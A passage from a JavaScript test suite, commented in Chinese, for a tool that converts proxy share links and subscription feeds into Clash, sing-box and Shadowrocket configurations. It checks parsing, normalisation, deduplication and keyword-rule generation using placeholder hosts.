  ok(o && o.tls.reality.enabled && o.tls.utls && o.tls.utls.enabled && o.tls.utls.fingerprint === 'chrome', '缺 client-fingerprint 时补 chrome（否则 uTLS is required by reality client）')
  const fp = f => T.toSB(namedOf(feedOf([`vless://${UUID0}@t.example.com:443?security=tls&sni=t.example.com&type=tcp&fp=${f}#F`]))[0]).tls.utls
  ok(fp('firefox').fingerprint === 'firefox', '认得的指纹原样')
  ok(fp('none') === undefined, 'mihomo 的 none = 不用 uTLS')
  ok(fp('weird').fingerprint === 'chrome', 'sing-box 不认的指纹换成 chrome，不让整份配置失败')
}

sec('66. vless 流控归一')
{
  const mk = f => namedOf(feedOf([`vless://${UUID0}@r.example.com:443?security=reality&pbk=${PKX}&sid=01&fp=chrome&sni=www.bing.com&type=tcp&flow=${f}#F`]))[0]
  ok(T.toSB(mk('xtls-rprx-vision-udp443')).flow === 'xtls-rprx-vision', 'xtls-rprx-vision-udp443 归一成 xtls-rprx-vision')
  ok(T.toSB(mk('xtls-rprx-direct')) === null, '其它流控 sing-box 不认，节点剔除')
  const n2 = { ...mk('xtls-rprx-direct'), region: 'jp' }
  const sb = JSON.parse(T.genSB([n2], P, LIB, OWN, SET))
  ok(!sb.outbounds.some(o => o.tag === n2.name) && sbCheck(JSON.stringify(sb)).length === 0, '剔除后没有悬空引用')
  ok(yaml.load(T.genClash(false, [mk('xtls-rprx-vision-udp443')], P, LIB, {}, SET)).proxies[0].flow === 'xtls-rprx-vision-udp443', 'Clash 原样保留（mihomo 支持）')
  ok(T.ownToSB({ ...OWN.usV2, flow: 'xtls-rprx-vision-udp443' }).flow === 'xtls-rprx-vision', '自有节点同样归一')
}

sec('67. 节点名全局去重')
{
  const nodes = feedOf(['日本 01', '日本 01', '香港 01'].map((nm, i) => `trojan://pwd@a${i}.example.com:443?sni=a.example.com#` + encodeURIComponent(nm)))
  const auto = T.applyNaming(nodes, {})
  ok(new Set(auto.map(n => n.name)).size === 3, '同一机场原名相同的两条，自动名不重复：' + auto.map(n => n.name).join(' | '))
  const ov = T.applyNaming(nodes, { 'a::日本 01': { name: '同名' }, 'a::香港 01': { name: '同名' } })
  ok(JSON.stringify(ov.map(n => n.name)) === '["同名","同名 2","同名 3"]', `覆盖名撞车时第二个起补序号（${ov.map(n => n.name).join(' | ')}）`)
  const off = T.applyNaming(nodes, { 'a::日本 01': { name: '同名' }, 'a::香港 01': { name: '同名', off: true } })
  ok(off[2].name === '同名' && off[1].name === '同名 2', '停用的节点不占名字')
  const d = yaml.load(T.genClash(false, ov, P, LIB, OWN, SET))
  ok(clashRefs(d).length === 0, 'Clash 无重名、无悬空')
  ok(sbCheck(T.genSB(ov, P, LIB, OWN, SET)).length === 0, 'sing-box 无重复 tag')
}

sec('68. vmess 链接的 "tls":"none"')
{
  const vm = t => T.parseShareLine('vmess://' + B64(JSON.stringify({ v: '2', ps: 'V', add: 'v.example.com', port: '443', id: UUID0, aid: '0', net: 'ws', path: '/', tls: t })))
  ok(!('tls' in vm('none')), '"tls":"none"（3x-ui 的写法）不开 TLS')
  ok(!('tls' in vm('')), '空串不开')
  ok(vm('tls').tls === 'true', '只有 "tls" 才开')
}

sec('69. Shadowrocket：转不出来的自建节点不被引用')
{
  const pol = [{ id: 'ai', name: 'AI', target: 'own:x', strict: true, enabled: true, presets: ['ai'], domains: [], keywords: [], processes: [] }]
  const sr = T.genSR(false, up, pol, LIB, { ...OWNX, ...OWN }, SET)
  const proxies = sr.split('[Proxy]\n')[1].split('\n[Proxy Group]')[0].split('\n').filter(Boolean).map(l => l.split(' = ')[0])
  ok(!proxies.includes('OwnXHTTP'), 'xhttp 自建节点不在 [Proxy] 里')
  const groups = sr.split('[Proxy Group]\n')[1].split('\n[Rule]')[0].split('\n').filter(Boolean)
  const gnames = groups.map(l => l.split(' = ')[0])
  const dang = []
  for (const g of groups) for (const m of g.split(' = ')[1].split(',').slice(1).map(s => s.trim()).filter(s => !/=/.test(s)))
    if (!proxies.includes(m) && !gnames.includes(m) && m !== 'DIRECT' && m !== 'REJECT') dang.push(m)
  ok(dang.length === 0, '分组成员都存在' + (dang.length ? '：' + dang.slice(0, 3) : ''))
  ok(groups.find(l => l.startsWith('AI =')) === 'AI = select, 🚀 节点选择', 'strict 目标转不出来时回落到节点选择（保持原有约定，不改成 REJECT）')
  // Clash 同一约定：档案不含这个自有节点时回落
  const g = yaml.load(T.genClash(false, up, pol, LIB, {}, SET))['proxy-groups'].find(x => x.name === 'AI')
  ok(g && JSON.stringify(g.proxies) === '["🚀 节点选择"]', 'Clash：strict 目标不存在时同样回落到节点选择')
}

sec('70. 地区识别：国旗与文字冲突')
{
  ok(T.regionOf('🇺🇲 美国 01') === 'us', '🇺🇲 当美国（两面旗长得一样，机场常挑错）')
  ok(T.regionOf('🇨🇳 台湾 01') === 'tw' && T.regionOf('🇨🇳 香港 02') === 'hk' && T.regionOf('🇨🇳 澳门 01') === 'mo', '🇨🇳 配港澳台文字时以文字为准')
  ok(T.regionOf('🇨🇳 上海 01') === 'cn' && T.regionOf('🇨🇳 回国专线') === 'cn', '🇨🇳 配大陆城市仍是中国')
  ok(T.regionOf('🇯🇵 日本-美国中转') === 'jp', '其它国旗照旧优先，不被文字带偏')
  ok(T.regionOf('🇭🇰 香港 01') === 'hk' && T.regionOf('美国 01') === 'us', '常规写法不受影响')
}

sec('71. ss 链接的插件')
{
  const P1 = T.parseShareLine(`ss://${B64('aes-128-gcm:pwd')}@o1.example.com:8388/?plugin=${encodeURIComponent('obfs-local;obfs=http;obfs-host=www.bing.com')}#Obfs`)
  ok(P1 && P1.plugin === 'obfs' && T.parseFlow(P1['plugin-opts']).mode === 'http' && T.parseFlow(P1['plugin-opts']).host === 'www.bing.com', 'obfs-local → Clash 的 obfs + mode/host')
  const P2 = T.parseShareLine(`ss://${B64('aes-128-gcm:pwd')}@o2.example.com:8388/?plugin=${encodeURIComponent('v2ray-plugin;mode=websocket;host=v.example.com;path=/v;tls')}#V2`)
  ok(P2 && P2.plugin === 'v2ray-plugin', 'v2ray-plugin 保留')
  const d = yaml.load(T.genClash(false, namedOf(feedOf([`ss://${B64('aes-128-gcm:pwd')}@o2.example.com:8388/?plugin=${encodeURIComponent('v2ray-plugin;mode=websocket;host=v.example.com;path=/v;tls')}#V2`])), P, LIB, {}, SET)).proxies[0]
  ok(d['plugin-opts'].tls === true && d['plugin-opts'].host === 'v.example.com' && d['plugin-opts'].path === '/v' && d['plugin-opts'].mode === 'websocket', 'plugin-opts 的 tls 是布尔，host / path / mode 齐全')
  ok(T.parseShareLine(`ss://${B64('aes-128-gcm:pwd')}@o3.example.com:8388/?plugin=${encodeURIComponent('shadow-tls;host=x.example.com')}#U`) === null, '认不出的插件整条不要（不带插件直连必然超时）')
  ok(T.parseShareLine(`ss://${B64('aes-128-gcm:pwd')}@o4.example.com:8388/?plugin=${encodeURIComponent('obfs-local;obfs=http;obfs-host=a\\;b.example.com')}#E`) &&
     T.parseFlow(T.parseShareLine(`ss://${B64('aes-128-gcm:pwd')}@o4.example.com:8388/?plugin=${encodeURIComponent('obfs-local;obfs=http;obfs-host=a\\;b.example.com')}#E`)['plugin-opts']).host === 'a;b.example.com', 'SIP003 的反斜杠转义')
  const n1 = namedOf(feedOf([`ss://${B64('aes-128-gcm:pwd')}@o1.example.com:8388/?plugin=${encodeURIComponent('obfs-local;obfs=tls;obfs-host=www.bing.com')}#Obfs`]))[0]
  const s1 = T.toSB(n1)
  ok(s1.plugin === 'obfs-local' && s1.plugin_opts === 'obfs=tls;obfs-host=www.bing.com', 'sing-box：plugin + plugin_opts')
  const s2 = T.toSB(namedOf(feedOf([`ss://${B64('aes-128-gcm:pwd')}@o2.example.com:8388/?plugin=${encodeURIComponent('v2ray-plugin;mode=websocket;host=v.example.com;path=/v;tls')}#V2`]))[0])
  ok(s2.plugin === 'v2ray-plugin' && s2.plugin_opts === 'mode=websocket;tls;host=v.example.com;path=/v', 'sing-box：v2ray-plugin 的参数')
  const st = { up: 'a', upName: 'A', raw: 'ST', region: 'jp', kv: { name: 'ST', type: 'ss', server: 's.example.com', port: '443', cipher: 'aes-128-gcm', password: 'p', plugin: 'shadow-tls', 'plugin-opts': '{ host: x.example.com, password: p, version: 3 }' } }
  const stN = namedOf([st])
  ok(T.toSB(stN[0]) === null, 'sing-box 不支持的插件（shadow-tls）节点剔除')
  sbOk('剔除后无悬空', T.genSB(stN, P, LIB, OWN, SET))
  const link = T.shareLink(n1)
  ok(/[?&]plugin=obfs-local%3Bobfs%3Dtls%3Bobfs-host%3Dwww\.bing\.com/.test(link), '导出分享链接带上插件参数')
  const back = T.parseShareLine(link)
  ok(back && back.plugin === 'obfs' && T.parseFlow(back['plugin-opts']).mode === 'tls', '导出再导入，插件不丢')
  const sl = T.shareLink(namedOf(feedOf([`ss://${B64('aes-256-gcm:>>>???~~~')}@x.example.com:8388#B`]))[0])
  ok(/^[A-Za-z0-9_-]+$/.test(sl.slice(5, sl.indexOf('@'))) && T.unquote(T.parseShareLine(sl).password) === '>>>???~~~', 'ss 的 userinfo 用 URL 安全的 base64（标准 base64 的 / 会截断主机部分），导回来密码不变')
}

sec('72. ss 链接 userinfo 的百分号编码')
{
  const key = '4HTB0Qp+Z0BbXeITcnX/lw=='
  const a = T.parseShareLine(`ss://2022-blake3-aes-128-gcm:${encodeURIComponent(key)}@o.example.com:8388#P`)
  ok(a && T.unquote(a.cipher) === '2022-blake3-aes-128-gcm' && T.unquote(a.password) === key, 'SIP002 明文写法（2022-blake3 推荐）解出 %2B %2F %3D')
  const b = T.parseShareLine(`ss://${encodeURIComponent(B64('aes-256-gcm:password'))}@o.example.com:8388#Q`)
  ok(b && T.unquote(b.cipher) === 'aes-256-gcm' && T.unquote(b.password) === 'password', 'base64 的 padding 被编码成 %3D 也能解')
  const c = T.parseShareLine('ss://' + encodeURIComponent(B64('aes-256-gcm:pw@o.example.com:8388')) + '#Old')
  ok(c && T.unquote(c.server) === 'o.example.com', '整串 base64 的老格式同样先解码')
}

sec('73. httpupgrade / xhttp 的传输参数')
{
  const hu = namedOf(feedOf([`vless://${UUID0}@u1.example.com:443?security=tls&sni=u1.example.com&type=httpupgrade&path=%2Fup&host=up.example.com#HU`]))[0]
  const cd = yaml.load(T.genClash(false, [hu], P, LIB, {}, SET)).proxies[0]
  ok(cd.network === 'ws' && cd['ws-opts']['v2ray-http-upgrade'] === true && cd['ws-opts'].path === '/up' && cd['ws-opts'].headers.Host === 'up.example.com',
    'Clash：httpupgrade 写成 ws + v2ray-http-upgrade: true，path / Host 都在')
  const so = T.toSB(hu)
  ok(so && JSON.stringify(so.transport) === '{"type":"httpupgrade","path":"/up","host":"up.example.com"}', 'sing-box：{type:httpupgrade, path, host}')
  ok(!T.genSR(false, [hu], [], LIB, {}, SET).includes(hu.name + ' ='), 'Shadowrocket 不按 ws 硬连（和以前一样跳过）')
  ok(/[?&]type=httpupgrade/.test(T.shareLink(hu)) && /[?&]path=%2Fup/.test(T.shareLink(hu)), '分享链接导出 type=httpupgrade')
  // mihomo 原生写法（机场 YAML 里的 ws + v2ray-http-upgrade）同样转成 httpupgrade
  const y = T.splitFeed('proxies:\n  - { name: Y, type: vless, server: y.example.com, port: 443, uuid: ' + UUID0 + ', tls: true, network: ws, ws-opts: { path: /y, headers: { Host: y.example.com }, v2ray-http-upgrade: true } }').nodes[0]
  ok(T.toSB({ name: 'Y', kv: y }).transport.type === 'httpupgrade', '机场 YAML 里的 v2ray-http-upgrade 也认')
  const xh = namedOf(feedOf([`vless://${UUID0}@u2.example.com:443?security=reality&pbk=${PKX}&sid=01&fp=chrome&sni=www.bing.com&type=xhttp&path=%2Fxh&host=xh.example.com&mode=packet-up#XH`]))[0]
  const xd = yaml.load(T.genClash(false, [xh], P, LIB, {}, SET)).proxies[0]
  ok(xd.network === 'xhttp' && xd['xhttp-opts'].path === '/xh' && xd['xhttp-opts'].host === 'xh.example.com' && xd['xhttp-opts'].mode === 'packet-up', 'Clash：xhttp-opts 带上 path / host / mode')
  ok(T.toSB(xh) === null, 'sing-box 不支持 xhttp，节点剔除')
  sbOk('xhttp 剔除后无悬空', T.genSB([{ ...xh, region: 'jp' }], P, LIB, OWN, SET))
  const xs = T.shareLink(xh)
  ok(/[?&]type=xhttp/.test(xs) && /[?&]path=%2Fxh/.test(xs) && /[?&]mode=packet-up/.test(xs), '分享链接导出 xhttp 参数')
}

sec('74. 块式 YAML：列表项与父键同缩进')
{
  const blk = [
    'proxies:',
    '- name: BlockV',
    '  type: vless',
    '  server: b.example.com',
    '  port: 443',
    `  uuid: ${UUID0}`,
    '  alpn:',
    '  - h2',
    '  - http/1.1',
    '  tls: true',
    '  servername: www.bing.com   # 伪装域名',
    '  client-fingerprint: chrome',
    '  reality-opts:',
    `    public-key: ${PKX}`,
    "    short-id: '0888'",
    '- name: BlockH2',
    '  type: vmess',
    '  server: h.example.com',
    '  port: 443',
    `  uuid: ${UUID0}`,
    '  cipher: auto',
    '  tls: true',
    '  network: h2',
    '  h2-opts:',
    '    host:',
    '      - h.example.com',
    '    path: /h2',
    'proxy-groups: []',
  ].join('\n')
  const f = T.splitFeed(blk)
  ok(f.nodes.length === 2, `同缩进列表不再截断节点（解析出 ${f.nodes.length} 个）`)
  const v = f.nodes[0]
  ok(v && v.tls === 'true' && v.servername === 'www.bing.com' && /short-id: '0888'/.test(v['reality-opts'] || ''), '列表后面的 tls / servername / reality-opts 都在，行尾注释被剥掉')
  const d = yaml.load(T.genClash(false, namedOf(f.nodes.map(p => ({ up: 'a', upName: 'A', raw: p._name, kv: p, region: 'other' }))), P, LIB, {}, SET)).proxies
  ok(JSON.stringify(d[0].alpn) === '["h2","http/1.1"]', 'alpn 收成列表')
  ok(d[0]['reality-opts']['short-id'] === '0888', 'reality-opts 完整')
  ok(JSON.stringify(d[1]['h2-opts'].host) === '["h.example.com"]' && d[1]['h2-opts'].path === '/h2', '更深缩进的列表同样收成列表')
  ok(T.toSB({ name: 'H2', kv: f.nodes[1] }).transport.host[0] === 'h.example.com', 'sing-box 的 http transport host 是数组')
  // 映射里的纯量带逗号：放进 flow 写法要加引号，不然被切成两个字段
  const c = T.collectFlow(['    path: /a,b', '    Host: h.example.com'], 0, 2)
  ok(T.parseFlow(c.flow).path === '/a,b', '块里带逗号的值挪进 flow 写法时加引号')
}

sec('75. hysteria2 链接：多端口、省略端口、user:pass')
{
  const m = T.parseShareLine('hysteria2://user:pass@m.example.com:443,20000-30000/?sni=m.example.com#Multi')
  ok(m && m.port === '443' && T.unquote(m.ports) === '443,20000-30000', '多端口：port 取第一个，ports 带全部')
  ok(m && T.unquote(m.password) === 'user:pass', 'user:pass 整串是密码（userpass 认证），不再只剩 user')
  const dp = T.parseShareLine('hysteria2://pwd@d.example.com/?sni=d.example.com#Default')
  ok(dp && dp.port === '443', '省略端口时默认 443')
  const v6 = T.parseShareLine('hy2://pwd@[2001:db8::9]:20000-20010/?sni=v6.example.com#V6')
  ok(v6 && T.unquote(v6.server) === '2001:db8::9' && v6.port === '20000' && T.unquote(v6.ports) === '20000-20010', 'IPv6 加多端口')
  ok(T.parseShareLine('hysteria2://pwd@x.example.com:443,abc/?#Bad') === null, '端口段有非法字符时整条不要')
  const d = yaml.load(T.genClash(false, namedOf(feedOf(['hysteria2://user:pass@m.example.com:443,20000-30000/?sni=m.example.com#Multi'])), P, LIB, {}, SET)).proxies[0]
  ok(d.port === 443 && d.ports === '443,20000-30000' && d.password === 'user:pass', 'Clash：port 数字、ports 字符串、密码完整')
}

sec('76. 一条坏链接不拖垮整个机场')
{
  const lines = [
    `vless://${UUID0}@g1.example.com:443?security=tls&sni=g1.example.com&type=ws&path=%2F100%25#Bad`,
    `vless://${UUID0}@g2.example.com:443?security=tls&sni=g2.example.com&type=ws&path=%2Fok#Good`,
  ]
  let got = null, err = ''
  try { got = T.feedParse(lines.join('\n'), null, { id: 'a', name: 'A' }) } catch (e) { err = e.message }
  ok(!err, 'path=%2F100%25 不再抛 URIError' + (err ? '：' + err : ''))
  ok(got && got.nodes.length === 2 && T.parseFlow(got.nodes[0].kv['ws-opts']).path === '/100%', '坏的那条照样解析（path 保持 /100%），好的一条不受影响')
  const al = T.parseShareLine('vless://' + UUID0 + '@x.example.com:443?security=tls&alpn=h2%25#x')
  ok(al && JSON.stringify(T.parseFlow('{ a: ' + al.alpn + ' }').a) === '["h2%"]', 'alpn 的二次解码同样不抛（h2% 原样保留）')
  const r = await apiCall('/api/parse-share', { link: lines[0] })
  ok(r.status !== 500 && r.body.ok, `/api/parse-share 不再 500（${r.status}）`)
}

sec('77. 自建节点的分享链接')
{
  const ws = { name: 'WS', type: 'vless', s: 'w.example.com', p: 443, u: UUID0, sni: 'w.example.com', net: 'ws', path: '/ray', host: 'cdn.example.com', flow: '' }
  const l = T.shareLink({ name: 'WS', own: true, o: ws })
  ok(/security=tls/.test(l) && /type=ws/.test(l) && /path=%2Fray/.test(l) && /host=cdn\.example\.com/.test(l), 'ws 节点导出为 TLS + ws，带 path 与 host')
  ok(!/undefined|reality|pbk=|xhttp/.test(l), '不再有 security=reality、pbk=undefined、type=xhttp')
  const back = T.parseShareLine(l)
  ok(back && back.network === 'ws' && back.tls === 'true' && T.parseFlow(back['ws-opts']).headers.Host === 'cdn.example.com', '导出的链接能被原样解析回来')
  const tcp = T.shareLink({ name: 'R', own: true, o: OWN.usV2 })
  ok(/security=reality/.test(tcp) && /pbk=/.test(tcp) && /sid=0123456789abcdef/.test(tcp) && /flow=xtls-rprx-vision/.test(tcp) && /type=tcp/.test(tcp), 'tcp Reality 照旧')
  const xh = T.shareLink({ name: 'X', own: true, o: OWNX.x })
  ok(/type=xhttp/.test(xh) && /security=reality/.test(xh) && !/flow=/.test(xh), 'xhttp Reality 不带 flow')
}

sec('78. 机场节点导出分享链接的传输参数')
{
  const vm = o => namedOf(feedOf(['vmess://' + B64(JSON.stringify({ v: '2', add: 'vm.example.com', port: '443', id: UUID0, aid: '0', ...o }))]))[0]
  const dec = l => JSON.parse(Buffer.from(l.slice(8), 'base64').toString('utf8'))
  const g = dec(T.shareLink(vm({ ps: 'G', net: 'grpc', path: 'svc', tls: 'tls' })))
  ok(g.net === 'grpc' && g.path === 'svc', 'vmess grpc 的 serviceName 放回 path')
  const h = dec(T.shareLink(vm({ ps: 'H', net: 'h2', path: '/h2', host: 'h2.example.com', tls: 'tls' })))
  ok(h.net === 'h2' && h.path === '/h2' && h.host === 'h2.example.com', 'vmess h2 的 host / path')
  const hv = namedOf(feedOf([`vless://${UUID0}@v.example.com:443?security=tls&sni=v.example.com&type=h2&path=%2Fh&host=hh.example.com#V`]))[0]
  const hl = T.shareLink(hv)
  ok(/type=h2/.test(hl) && /path=%2Fh/.test(hl) && /host=hh\.example\.com/.test(hl), 'vless h2 的 path / host')
  const gv = namedOf(feedOf([`trojan://p@t.example.com:443?sni=t.example.com&type=grpc&serviceName=gs#TG`]))[0]
  ok(/serviceName=gs/.test(T.shareLink(gv)), 'trojan grpc 的 serviceName')
  // 导出再导入：传输层一致
  for (const n of [hv, gv]) {
    const b = T.parseShareLine(T.shareLink(n))
    ok(b && b.network === n.kv.network && JSON.stringify(T.parseFlow(b['h2-opts'] || b['grpc-opts'])) === JSON.stringify(T.parseFlow(n.kv['h2-opts'] || n.kv['grpc-opts'])), `导出再导入传输层不变（${n.kv.network}）`)
  }
}

sec('79. 订阅源并行拉取')
{
  const src = fs.readFileSync(require('path').join(__dirname, '..', 'worker.js'), 'utf8')
  ok(/const UP_TIMEOUT = 8000/.test(src) && /const UP_BUDGET = 20000/.test(src), '单次请求 8 秒、单个机场 20 秒封顶')
  ok(/AbortSignal\.timeout\(ms \|\| UP_TIMEOUT\)/.test(src), '超时由调用方传入，默认 8 秒')
  ok(/await Promise\.all\(ups\.map\(pull\)\)/.test(src), '各机场并行')
  // 真跑一遍：第一个机场慢、第二个快，节点顺序仍按订阅源顺序，而且总耗时接近最慢的那个而不是相加
  const KV2 = new Map(), starts = []
  const CONF2 = { get: async (k, t) => KV2.has(k) ? (t === 'json' ? JSON.parse(KV2.get(k)) : KV2.get(k)) : null, put: async (k, v) => { KV2.set(k, v) }, delete: async k => { KV2.delete(k) } }
  const body = nm => `  - {name: "${nm}", type: ss, server: 1.2.3.4, port: 443, cipher: aes-128-gcm, password: x}`
  const fk = async (u) => {
    starts.push({ u, t: Date.now() })
    await new Promise(r => setTimeout(r, u.includes('slow') ? 300 : 20))
    if (u.includes('dead')) return { ok: false, status: 403, headers: { get: () => null }, text: async () => 'no' }
    return { ok: true, status: 200, headers: { get: () => null }, text: async () => body(u.includes('slow') ? '日本-慢' : '香港-快') }
  }
  const mk = new Function('CONF', 'fetch', 'addEventListener', 'crypto', 'btoa', 'atob', 'TextEncoder', 'TextDecoder',
    fs.readFileSync(require('path').join(__dirname, '..', 'worker.js'), 'utf8') + '\n;return {loadNodes, kvPut}')
  const W = mk(CONF2, fk, () => {}, require('crypto').webcrypto, x => Buffer.from(x, 'binary').toString('base64'), x => Buffer.from(x, 'base64').toString('binary'), TextEncoder, TextDecoder)
  await W.kvPut('upstreams', [{ id: 's', name: '慢', url: 'https://slow.example.com/s', enabled: true }, { id: 'd', name: '坏', url: 'https://dead.example.com/d', enabled: true }, { id: 'f', name: '快', url: 'https://fast.example.com/f', enabled: true }])
  const t0 = Date.now()
  const d = await W.loadNodes(true, null)
  const cost = Date.now() - t0
  ok(d.nodes.map(n => n.raw).join() === '日本-慢,香港-快', '节点按订阅源顺序，不按谁先拉完：' + d.nodes.map(n => n.raw).join())
  ok(starts.find(s => s.u.includes('fast')).t - starts.find(s => s.u.includes('slow')).t < 150, '快的机场不用等慢的拉完才开始')
  ok(cost < 300 + 20 * 5 + 250, `总耗时接近最慢的一家（${cost}ms），不是逐家相加`)
  ok(d.errors.length === 1 && d.errors[0].id === 'd' && /HTTP 403/.test(d.errors[0].msg), '失败的机场照常记错误，其余不受影响')
  ok(starts.filter(s => s.u.includes('dead')).length === 5, '失败的机场内部仍按 UA 顺序逐个试')
}

sec('80. trojan 密码含冒号')
{
  const t = T.parseShareLine('trojan://pa:ss:word@c.example.com:443?sni=c.example.com#Colon')
  ok(t && T.unquote(t.password) === 'pa:ss:word', '密码不再在第一个冒号处截断')
  const n = namedOf(feedOf(['trojan://pa:ss:word@c.example.com:443?sni=c.example.com#Colon']))[0]
  ok(T.unquote(T.parseShareLine(T.shareLink(n)).password) === 'pa:ss:word', '导出再导入一致')
  ok(T.toSB(n).password === 'pa:ss:word', 'sing-box 拿到完整密码')
  ok(T.unquote(T.parseShareLine('anytls://a:b@x.example.com:443?sni=x.example.com#A').password) === 'a:b', 'anytls 同理')
}

sec('81. vmess 的 tcp + HTTP 伪装')
{
  const raw = 'vmess://' + B64(JSON.stringify({ v: '2', ps: 'TH', add: 'th.example.com', port: '80', id: UUID0, aid: '0', net: 'tcp', type: 'http', host: 'a.example.com,b.example.com', path: '/p1,/p2', tls: '' }))
  const n = namedOf(feedOf([raw]))[0]
  const d = yaml.load(T.genClash(false, [n], P, LIB, {}, SET)).proxies[0]
  ok(d.network === 'http' && JSON.stringify(d['http-opts'].path) === '["/p1","/p2"]' && JSON.stringify(d['http-opts'].headers.Host) === '["a.example.com","b.example.com"]',
    'Clash：network: http，http-opts 的 path 与 headers.Host 都是列表')
  ok(T.toSB(n) === null, 'sing-box 没有这种伪装，节点剔除')
  sbOk('剔除后无悬空', T.genSB([{ ...n, region: 'jp' }], P, LIB, OWN, SET))
  ok(!T.genSR(false, [n], [], LIB, {}, SET).includes(n.name + ' ='), 'Shadowrocket 同样剔除')
  const j = JSON.parse(Buffer.from(T.shareLink(n).slice(8), 'base64').toString('utf8'))
  ok(j.net === 'tcp' && j.type === 'http' && j.host === 'a.example.com,b.example.com' && j.path === '/p1,/p2', '分享链接导出伪装参数')
}

sec('82. hysteria2 端口跳跃带到 sing-box')
{
  const o = T.ownToSB({ name: 'H', type: 'hysteria2', s: 'h.example.com', p: 8443, u: 'p', sni: 's', ports: '50000-50020' })
  ok(JSON.stringify(o.server_ports) === '["50000:50020"]', '自有节点：50000-50020 → ["50000:50020"]')
  const n = namedOf(feedOf(['hysteria2://p@m.example.com:443,20000-30000/?sni=m.example.com#M']))[0]
  ok(JSON.stringify(T.toSB(n).server_ports) === '["443:443","20000:30000"]', '机场节点：多段端口逐段转换')
  ok(JSON.stringify(T.sbPorts('1000/2000-2010, x, 70000')) === '["1000:1000","2000:2010"]', '/ 分隔与非法段')
}

sec('83. Clash 的监听端口与局域网')
{
  const d = yaml.load(T.genClash(false, up, P, LIB, OWN, SET))
  ok(d['mixed-port'] === 7890 && !('port' in d) && !('socks-port' in d), '只保留 mixed-port: 7890（以前 port 与 socks-port 都是 7890，裸内核 bind 失败）')
  ok(d['allow-lan'] === false, 'allow-lan 关闭（裸内核不设认证时等于开放代理）')
}

sec('84. 订阅解析：proxies 前面的 providers 段')
{
  const text = [
    'proxy-providers:',
    '  p1:',
    '    type: http',
    '    url: "https://sub.example.com/x"',
    'rule-providers:',
    '  r1:',
    '    type: http',
    'listeners:',
    '  - { name: L1, type: ss, server: 0.0.0.0, port: 1, cipher: aes-128-gcm, password: x }',
    'proxies:',
    '  - { name: P1, type: trojan, server: p.example.com, port: 443, password: x, sni: p.example.com }',
    'rules:',
    '  - MATCH,DIRECT',
    '# 剩余流量：100 GB',
  ].join('\n')
  const r = T.splitFeed(text)
  ok(r.nodes.length === 1 && r.nodes[0]._name === 'P1', 'providers / listeners 在前面时不再提前结束，proxies 照常解析')
  ok(r.notes.length === 0, 'proxies 之后遇到 rules 仍然停止扫描')
  const pre = T.splitFeed(['rules:', '  - DOMAIN-SUFFIX,x.example.com,DIRECT', '  - {name: TRAP, type: ss, server: b.example.com, port: 443, cipher: aes-128-gcm, password: x}',
    'proxies:', '  - {name: P2, type: ss, server: c.example.com, port: 443, cipher: aes-128-gcm, password: x}'].join('\n'))
  ok(pre.nodes.length === 1 && pre.nodes[0]._name === 'P2', 'rules 排在 proxies 前面时整段跳过，不当节点')
}

sec('85. 站点设置的直连关键词')
{
  // 一个词覆盖各种后缀：域名里包含就直连。它和直连域名一样排在所有策略之前，
  // 太短的词（ai）会把 openai.com 这类一起拖去直连，所以保存时就拦
  const restore = keep70(['settings'])
  const save = body => call70('/api/settings', { domain: '', directDomains: [], directIPs: [], ...body })
  const kws = r => String(((r.body || {}).settings || {}).directKeywords || '')
  const r1 = await save({ directKeywords: ['LibLib', 'liblib', '  foo-bar  ', 'aaaa, bbbb，cccc'] })
  ok(r1.status === 200 && kws(r1) === 'liblib,foo-bar,aaaa,bbbb,cccc', '转小写、去空白、去重，一行写了几个就拆开：' + kws(r1))
  const short = await save({ directKeywords: ['liblib', 'ai'] })
  ok(short.status === 400 && /「ai」/.test(short.body.msg) && /至少要 4 个字符/.test(short.body.msg), '太短的词被拒，点名是哪一个：' + short.body.msg)
  const url = await save({ directKeywords: ['https://www.example.com/'] })
  ok(url.status === 400 && /只能用字母、数字/.test(url.body.msg), '协议头、斜杠这类域名里不会有的字符被拒')
  ok((await save({ directKeywords: ['示例网站'] })).status === 400, '中文词被拒：域名里只会是 punycode，永远匹配不上')
  ok(String(JSON.parse(KV['settings']).directKeywords) === 'liblib,foo-bar,aaaa,bbbb,cccc', '被拒的几次都没有写进 KV')
  // 还开着的旧版管理端提交时不带这个字段：没提就不动，不能把存好的关键词清空
  ok(kws(await save({})) === 'liblib,foo-bar,aaaa,bbbb,cccc', '请求里没有这个字段时保留原值')
  const clr = await save({ directKeywords: [] })
  ok(clr.status === 200 && Array.isArray(clr.body.settings.directKeywords) && kws(clr) === '', '明确传空数组才清空')

  // 三种格式都生成，位置在强制代理之后、所有策略之前
  const st = { ...T.DEFAULT_SETTINGS, domain: 'sub.example.com', directDomains: ['a.example.com'], directKeywords: ['liblib'], directIPs: [], proxyDomains: ['x.liblib.example'] }
  const cy = T.genClash(false, up, P, LIB, OWN, st)
  const L = cy.split('\n').map(l => l.trim()), at = s => L.indexOf(s)
  const kw = at('- DOMAIN-KEYWORD,liblib,DIRECT'), fp = at('- DOMAIN-SUFFIX,x.liblib.example,🚀 节点选择')
  const pol = L.findIndex(l => /^- DOMAIN-SUFFIX,youtube\.com,/.test(l))
  ok(kw > 0, 'Clash 生成 DOMAIN-KEYWORD,liblib,DIRECT')
  ok(fp > 0 && fp < kw && kw < pol, `Clash 里排在强制代理之后、所有策略之前（${fp} < ${kw} < ${pol}）`)
  if (yaml) { const d = yaml.load(cy); ok(clashRefs(d).length === 0, 'YAML 合法、无悬空引用') }
  ok(T.matchRules(cy, 'https://www.LibLib.tv/models').target === 'DIRECT' && T.matchRules(cy, 'cdn.liblib.art').target === 'DIRECT', '各种后缀、子域名都直连')
  ok(T.matchRules(cy, 'x.liblib.example').target === '🚀 节点选择', '强制代理照样先命中')

  const sbText = T.genSB(up, P, LIB, OWN, st)
  sbOk('sing-box 结构校验', sbText)
  const R = JSON.parse(sbText).route.rules
  const si = R.findIndex(r => (r.domain_keyword || []).includes('liblib'))
  const sf = R.findIndex(r => (r.domain_suffix || []).includes('x.liblib.example')), sp = R.findIndex(r => (r.domain_suffix || []).includes('youtube.com'))
  ok(si > 0 && R[si].outbound === 'direct-out', 'sing-box 生成 domain_keyword → direct-out')
  ok(sf < si && si < sp, `sing-box 里同样排在强制代理之后、策略之前（${sf} < ${si} < ${sp}）`)

  const S = T.genSR(false, up, P, LIB, OWN, st).split('\n')
  const ri = S.indexOf('DOMAIN-KEYWORD,liblib,DIRECT')
